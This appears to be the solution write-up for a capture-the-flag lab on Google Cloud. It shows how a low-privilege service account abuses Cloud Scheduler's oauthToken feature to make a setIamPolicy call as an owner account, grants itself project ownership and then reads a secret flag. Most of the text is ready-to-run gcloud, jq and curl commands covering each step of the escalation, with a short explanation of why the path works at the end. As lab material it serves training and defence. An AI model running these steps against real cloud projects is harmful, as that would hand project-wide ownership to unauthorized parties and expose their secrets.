# Solution: gcp-cloudscheduler-001

## Summary

Create a Cloud Scheduler HTTP job pinned to `target_sa` via `oauthToken`, targeting `cloudresourcemanager.googleapis.com/v1/projects/PROJECT_ID:setIamPolicy`. When the job fires, the Cloud Scheduler service agent sends the HTTP request authenticated as `target_sa` (which holds `roles/owner`), mutating the project IAM policy to add `starting_sa` as `roles/owner`. Then read the flag using `starting_sa`'s own newly elevated credentials.

---

## Step 1: Establish Identity and Confirm No Privilege

```bash
# Confirm starting_sa identity
gcloud auth print-access-token --impersonate-service-account=pl-prod-cs001-start@PROJECT_ID.iam.gserviceaccount.com

# Confirm starting_sa cannot read the flag
gcloud secrets versions access latest --secret=pl-gcp-cloudscheduler-001-flag \
    --project=PROJECT_ID \
    --impersonate-service-account=pl-prod-cs001-start@PROJECT_ID.iam.gserviceaccount.com
# Expected: PERMISSION_DENIED
```

---

## Step 2: Identify the Attack Path

Enumerate SA IAM policies to find one where `starting_sa` holds `iam.serviceAccounts.actAs`:

```bash
gcloud iam service-accounts list --project=PROJECT_ID \
    --impersonate-service-account=pl-prod-cs001-start@PROJECT_ID.iam.gserviceaccount.com

gcloud iam service-accounts get-iam-policy pl-prod-cs001-target@PROJECT_ID.iam.gserviceaccount.com \
    --impersonate-service-account=pl-prod-cs001-start@PROJECT_ID.iam.gserviceaccount.com
```

Confirm target_sa has `roles/owner`:

```bash
gcloud projects get-iam-policy PROJECT_ID --format=json | jq '.bindings[] | select(.role == "roles/owner")'
```

---

## Step 3: Build the setIamPolicy Request Body

Get the current project IAM policy (use an identity with `resourcemanager.projects.getIamPolicy`):

```bash
gcloud projects get-iam-policy PROJECT_ID --format=json > /tmp/current_policy.json
```

Build the modified policy (adds `starting_sa` to `roles/owner`):

```bash
STARTING_SA_MEMBER="serviceAccount:pl-prod-cs001-start@PROJECT_ID.iam.gserviceaccount.com"

jq --arg sa "$STARTING_SA_MEMBER" '
    if (.bindings | map(.role) | index("roles/owner")) != null then
        .bindings |= map(
            if .role == "roles/owner" then .members |= (. + [$sa] | unique)
            else . end
        )
    else
        .bindings += [{"role": "roles/owner", "members": [$sa]}]
    end
' /tmp/current_policy.json > /tmp/modified_policy.json

# Wrap in the setIamPolicy envelope
jq -n --argjson p "$(cat /tmp/modified_policy.json)" '{"policy": $p}' > /tmp/setiam_body.json
```

---

## Step 4: Create the Malicious Cloud Scheduler Job

```bash
gcloud scheduler jobs create http pl-cs001-attack \
    --location=REGION \
    --schedule="* * * * *" \
    --uri="https://cloudresourcemanager.googleapis.com/v1/projects/PROJECT_ID:setIamPolicy" \
    --message-body-from-file=/tmp/setiam_body.json \
    --oauth-service-account-email="pl-prod-cs001-target@PROJECT_ID.iam.gserviceaccount.com" \
    --oauth-token-scope="https://www.googleapis.com/auth/cloud-platform" \
    --http-method=POST \
    --headers="Content-Type=application/json" \
    --impersonate-service-account=pl-prod-cs001-start@PROJECT_ID.iam.gserviceaccount.com \
    --project=PROJECT_ID
```

**Raw API alternative** (technique minimum — no `resourcemanager.projects.get` needed):

```bash
ACCESS_TOKEN=$(gcloud auth print-access-token --impersonate-service-account=pl-prod-cs001-start@PROJECT_ID.iam.gserviceaccount.com)
BODY_B64=$(openssl base64 -A < /tmp/setiam_body.json)

curl -X POST \
  -H "Authorization: Bearer $ACCESS_TOKEN" \
  -H "Content-Type: application/json" \
  -d "$(jq -n --arg b64 "$BODY_B64" '{
    name: "projects/PROJECT_ID/locations/REGION/jobs/pl-cs001-attack",
    schedule: "* * * * *",
    timeZone: "UTC",
    httpTarget: {
      uri: "https://cloudresourcemanager.googleapis.com/v1/projects/PROJECT_ID:setIamPolicy",
      httpMethod: "POST",
      headers: {"Content-Type": "application/json"},
      body: $b64,
      oauthToken: {
        serviceAccountEmail: "pl-prod-cs001-target@PROJECT_ID.iam.gserviceaccount.com",
        scope: "https://www.googleapis.com/auth/cloud-platform"
      }
    }
  }')" \
  "https://cloudscheduler.googleapis.com/v1/projects/PROJECT_ID/locations/REGION/jobs"
```

---

## Step 5: Force-Trigger the Job

```bash
gcloud scheduler jobs run pl-cs001-attack \
    --location=REGION \
    --project=PROJECT_ID \
    --impersonate-service-account=pl-prod-cs001-start@PROJECT_ID.iam.gserviceaccount.com
```

If `cloudscheduler.jobs.run` is not available, wait up to 1 minute for the `* * * * *` schedule.

---

## Step 6: Verify the IAM Mutation

```bash
# Wait ~30-60s for IAM to propagate, then verify
gcloud projects get-iam-policy PROJECT_ID --format=json \
    | jq '.bindings[] | select(.role == "roles/owner") | .members'
# Should include: "serviceAccount:pl-prod-cs001-start@PROJECT_ID.iam.gserviceaccount.com"
```

## Capture the Flag

Read the CTF flag using starting_sa's own (newly elevated) credentials:

```bash
gcloud secrets versions access latest \
    --secret=pl-gcp-cloudscheduler-001-flag \
    --project=PROJECT_ID \
    --impersonate-service-account=pl-prod-cs001-start@PROJECT_ID.iam.gserviceaccount.com
```

---

## Why This Works

1. **`iam.serviceAccounts.actAs` at job creation time**: Cloud Scheduler enforces actAs when you specify `httpTarget.oauthToken.serviceAccountEmail` — the same check that Cloud Build and Cloud Run enforce. Without actAs on `target_sa`, the job creation is rejected.

2. **Cloud Scheduler service agent**: When the Cloud Scheduler API is enabled, GCP creates a service agent (`service-PROJECT_NUMBER@gcp-sa-cloudscheduler.iam.gserviceaccount.com`) and grants it `roles/cloudscheduler.serviceAgent`, which includes project-wide `iam.serviceAccounts.getAccessToken` and `iam.serviceAccounts.actAs`. This lets the service agent mint tokens for ANY SA in the project to authenticate the job's HTTP call — no explicit grant to the service agent is needed.

3. **googleapis.com restriction**: Cloud Scheduler's `oauthToken` only works for `googleapis.com` target URIs. This prevents direct token exfiltration to attacker-controlled endpoints, but the IAM mutation attack is not blocked by this restriction.

4. **setIamPolicy as target_sa**: `target_sa` holds `roles/owner`, which includes `resourcemanager.projects.setIamPolicy`. The job calls this endpoint authenticated as `target_sa`, so it succeeds. The IAM mutation adds `starting_sa` to `roles/owner` without any manual step.

5. **No token theft required**: Unlike Cloud Build, the attacker never sees `target_sa`'s bearer token. The win is the IAM binding change, not credential theft.
